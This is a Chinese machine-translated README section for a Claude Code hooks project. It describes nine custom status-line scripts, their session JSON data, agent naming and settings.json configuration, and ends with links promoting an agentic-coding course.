输出样式修改 Claude 的系统提示以更改响应格式，而不影响核心功能。每个样式都是一个 Markdown 文件，其中 YAML frontmatter 定义了名称、描述和格式说明。


## 自定义状态行

> **观看演练：** 请访问 [https://youtu.be/mJhsWrEv-Go](https://youtu.be/mJhsWrEv-Go) 查看这些功能的实际应用

该项目包括增强的克劳德代码状态行，可显示实时对话上下文。在 Claude Code 会话期间，状态行在终端底部提供动态信息。有关完整详细信息，请参阅[官方文档](https://docs.anthropic.com/en/docs/claude-code/statusline)。

### 可用状态行

**位置：** `.claude/status_lines/`

|版本 |文件 |描述 |特点|
| -------- | ------------------- | ----------------- | --------------------------------------------------------------------------- |
| **v1** | `status_line.py` |基本 MVP | Git 分支、目录、模型信息 |
| **v2** | `status_line_v2.py` |智能提示|最新提示（250 个字符），按任务类型进行颜色编码 |
| **v3** | `status_line_v3.py` |代理会议 |代理商名称、型号、最近3条提示 |
| **v4** | `status_line_v4.py` |扩展元数据|代理名称、型号、最新提示、自定义键值对 |
| **v5** | `status_line_v5.py` |成本追踪|型号、成本 ($)、生产线变更 (+/-)、会话持续时间 |
| **v6** | `status_line_v6.py` |上下文窗口 |可视化使用情况栏、百分比、剩余代币 |
| **v7** | `status_line_v7.py` |持续时间计时器 |会话时间、开始时间、可选结束时间 |
| **v8** | `status_line_v8.py` |令牌/缓存统计 |输入/输出令牌、缓存创建/读取统计信息 |
| **v9** | `status_line_v9.py` |最小电力线 |具有电力线分隔符、git 分支、已使用百分比的程式化段 |

### 会话管理

状态行利用存储在`.claude/data/sessions/<session_id>.json`中的会话数据：

```json
{
  "session_id": "unique-session-id",
  "prompts": ["first prompt", "second prompt", ...],
  "agent_name": "Phoenix",  // Auto-generated unique name
  "extras": {              // v4: Custom metadata (optional)
    "project": "myapp",
    "status": "debugging",
    "environment": "prod"
  }
}
```

**代理命名：**
- 使用LLM服务自动生成唯一的代理名称
- 优先级：Ollama（本地）→ Anthropic → OpenAI → 后备名称
- 名称是单个单词、易于记忆的标识符（例如，Phoenix、Sage、Nova）
- 通过“user_prompt_submit.py”中的“--name-agent”标志启用

**自定义元数据 (v4)：**
- 使用`/update_status_line`命令添加自定义键值对
- 显示在状态行末尾的青色括号中
- 在克劳德代码交互中持续存在
- 示例：`/update_status_line <session_id> 项目 myapp`

### 配置

在 `.claude/settings.json` 中设置您的首选状态行：

```json
{
  "statusLine": {
    "type": "command",
    "command": "uv run $CLAUDE_PROJECT_DIR/.claude/status_lines/status_line_v3.py"
  }
}
```

**状态线功能：**
- **实时更新** - 消息更改时刷新（300 毫秒节流）
- **颜色编码** - 不同任务类型的视觉指示器
- **智能截断** - 优雅地管理长提示
- **会话持久性** - 维护跨交互的上下文

**任务类型指标 (v2/v3)：**
- 🔍 紫色 - 分析/搜索任务
- 💡 绿色 - 创建/实施任务
- 🔧 黄色 - 修复/调试任务
- 🗑️ 红色 - 删除任务
- ❓ 蓝色 - 问题
- 💬 默认 - 一般对话



## 掌握代理编码

> 为软件工程的未来做好准备

通过[战术代理编码]学习战术代理编码模式(https://agenticengineer.com/tropical-agentic-coding?y=ssvhooks)

关注 [IndyDevDan YouTube 频道](https://www.youtube.com/@indydevdan) 提高您的代理编码优势。